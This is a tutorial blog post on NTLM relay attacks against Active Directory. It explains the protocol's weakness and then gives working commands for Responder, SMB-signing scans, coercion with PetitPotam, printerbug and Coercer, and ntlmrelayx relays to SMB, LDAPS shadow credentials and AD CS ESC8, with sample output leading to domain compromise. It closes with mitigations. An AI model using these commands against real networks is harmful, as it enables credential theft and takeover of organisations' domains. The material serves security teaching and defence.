---
title: "NTLM Relay: Abusing the Lack of Mutual Authentication"
date: 2026-12-26
categories: [Tutorials, Active Directory]
tags: [ntlm, ntlm-relay, impacket, ntlmrelayx, coercion, adcs, esc8, ldap]
description: How NTLM authentication works, why it's vulnerable to relay attacks, and the practical commands to coerce authentication and relay it with ntlmrelayx.
---

## NTLM Authentication

NTLM (NT LAN Manager) is a legacy Microsoft Windows authentication protocol. Microsoft has historically maintained it for backward compatibility with older systems and applications.

NTLM uses a three-message challenge-response mechanism to verify a user's identity without transmitting the user's plaintext password or NT hash over the network.

Kerberos is the preferred authentication protocol in Active Directory environments. However, NTLM may still be used as a fallback when Kerberos authentication is unavailable and NTLM is permitted.

### How does NTLM authentication work?

1. **Authentication request (NEGOTIATE):** The client attempts to authenticate to the server and negotiates authentication capabilities.
2. **NTLM challenge (CHALLENGE):** The server generates an 8-byte random value, also known as a nonce, and sends it to the client.
3. **NTLM response (AUTHENTICATE):** The client uses password-derived cryptographic material and the challenge to calculate an authentication response.
4. **Authentication verification:** The response is validated using the corresponding account's credential material. For domain accounts, this normally involves a Domain Controller. If the response is valid, authentication succeeds, and the client can access resources for which it has permission.

![NTLM authentication process: NEGOTIATE, CHALLENGE, AUTHENTICATE, then authentication result, exchanged between a client workstation and a server](/assets/ntlm-relay/01-ntlm-authentication-process.png)

### Why is NTLM considered insecure?

Although NTLM does not send the user's password or NT hash over the network, it still has some security weaknesses.

One of its main weaknesses is the lack of mutual authentication. The server verifies the identity of the client, but the client cannot verify whether it is communicating with the legitimate server.

Because of this, an attacker may be able to act as an intermediary between the client and the server and forward authentication messages without knowing the user's password or NT hash.

---

## NTLM Relay

An NTLM relay attack is an attack where an attacker forwards NTLM authentication messages between a client and a server.

This is possible because NTLM does not guarantee that the client is authenticating to the server it originally intended to access.

The main advantage of NTLM relay for an attacker is that there is no need to know the victim's password, obtain the original NT hash, or crack the password. Instead, the attack takes advantage of an ongoing authentication process.

![Conceptual overview of NTLM relay: a client's authentication, intended for a legitimate server, is intercepted by an untrusted intermediary and relayed onward, exploiting NTLM's lack of mutual authentication](/assets/ntlm-relay/02-ntlm-relay-overview.png)

In practice, the attacker sits in a position to receive an authentication attempt meant for someone else, then immediately forwards (relays) it to a real target server, using it in real time before it expires.

---

## Setting Up the Attack

An NTLM relay attack has two moving parts: **getting a victim to authenticate to you**, and **relaying that authentication somewhere valuable** before it's used up.

### Step 1 — Make sure you're not capturing, you're relaying

If Responder is running with SMB and HTTP enabled, it will capture the NTLM hash itself instead of passing it through — which only gives you a hash to crack, not a live session. For relaying, those listeners need to be turned off in Responder's config so the authentication passes through untouched:

```bash
# /etc/responder/Responder.conf
SMB = Off
HTTP = Off
```

```bash
sudo responder -I eth0
```

### Step 2 — Check which targets are relayable

**What is SMB signing?** It's a security feature that uses a cryptographic signature to protect SMB messages exchanged between a client and a server, letting both sides verify that messages haven't been modified in transit. When it's disabled, SMB messages are exchanged without those signatures — so the receiver has no way to verify a message hasn't been tampered with, which is exactly what makes relaying an authentication onto that session possible.

NTLM relay to SMB only works against hosts with **SMB signing disabled**. Check this across the subnet first:

```bash
nxc smb 10.0.0.0/24 --gen-relay-list targets.txt
```

This produces a `targets.txt` of hosts where SMB signing is not enforced — these are your valid relay targets.

### Step 3 — Coerce authentication

Waiting for a user to authenticate naturally is unreliable. In practice, you usually **force** a machine account to authenticate to you using one of several coercion techniques against the Domain Controller or another server:

```bash
# PetitPotam - abuses MS-EFSRPC
python3 PetitPotam.py <attacker-ip> <target-dc-ip>

# PrinterBug - abuses MS-RPRN (print spooler)
python3 printerbug.py 'domain/user:password'@<target-dc-ip> <attacker-ip>

# Coercer - tries multiple coercion methods automatically
coercer coerce -l <attacker-ip> -t <target-dc-ip> -u 'user' -p 'password' -d 'domain'

# coerce_plus - NetExec module, tries multiple coercion methods (PetitPotam, PrinterBug, DFSCoerce, etc.) in one go
nxc smb <target> -M coerce_plus -o LISTENER=<attacker-ip>
```

Any of these makes the target machine account (often the DC itself, `DC01$`) initiate an SMB authentication attempt against our attacker box — which is exactly the authentication we want to relay.

### Step 4 — Relay it with ntlmrelayx

```bash
impacket-ntlmrelayx -tf targets.txt -smb2support
```

If the relayed account has local admin rights on the target, `ntlmrelayx` will automatically dump the SAM database:

```
[*] SMBD-Thread-5: Received connection from 10.0.0.15, attacking target smb://10.0.0.20
[*] Authenticating against smb://10.0.0.20 as DOMAIN/DC01$ SUCCEED
[*] Dumping local SAM hashes
```

---

## Relaying to LDAP — A More Valuable Target

Relaying straight to another machine's SMB only gets local admin on that one box. Relaying to **LDAP/LDAPS** against the Domain Controller is far more valuable, because it lets you make directory changes using the coerced account's privileges — most usefully, writing a **Shadow Credential** onto a target object if the relayed account has `GenericWrite`/`WriteProperty` there:

```bash
impacket-ntlmrelayx -t ldaps://<dc-ip> --shadow-credentials --shadow-target '<target-user>' -smb2support
```

If successful, this writes a `msDS-KeyCredentialLink` onto the target and hands back a `.pfx` certificate you can use to authenticate as them via PKINIT — no password reset required, and nothing in the account's password history changes.

---

## Relaying to AD CS Web Enrollment — ESC8

If the environment runs **AD CS with the HTTP enrollment endpoint enabled** (`certsrv`), relaying a coerced Domain Controller or privileged account's authentication there lets you request a certificate **as that account** directly:

```bash
impacket-ntlmrelayx -t https://<ca-server>/certsrv/certfnsh.asp --adcs -smb2support
```

```
[*] HTTPD(80): Received connection from 10.0.0.20, attacking target https://10.0.0.5/certsrv/certfnsh.asp
[*] HTTPD(80): Authenticating against https://10.0.0.5 as DOMAIN\DC01$ SUCCEED
[*] Base64 certificate of user DC01$ saved to file...
```

With a certificate for a Domain Controller's own machine account in hand, this can be chained directly into a DCSync via PKINIT authentication — full domain compromise, without ever touching a password.

---

## Why This Matters

NTLM relay doesn't require cracking anything or guessing a password — it piggybacks on authentication that was going to happen anyway. The real fix isn't a clever detection rule; it's removing the conditions that make relay possible in the first place: enforce SMB signing everywhere, enforce LDAP signing and channel binding, disable NTLM where it isn't needed, and disable the HTTP AD CS enrollment endpoint or require Extended Protection for Authentication (EPA) on it.
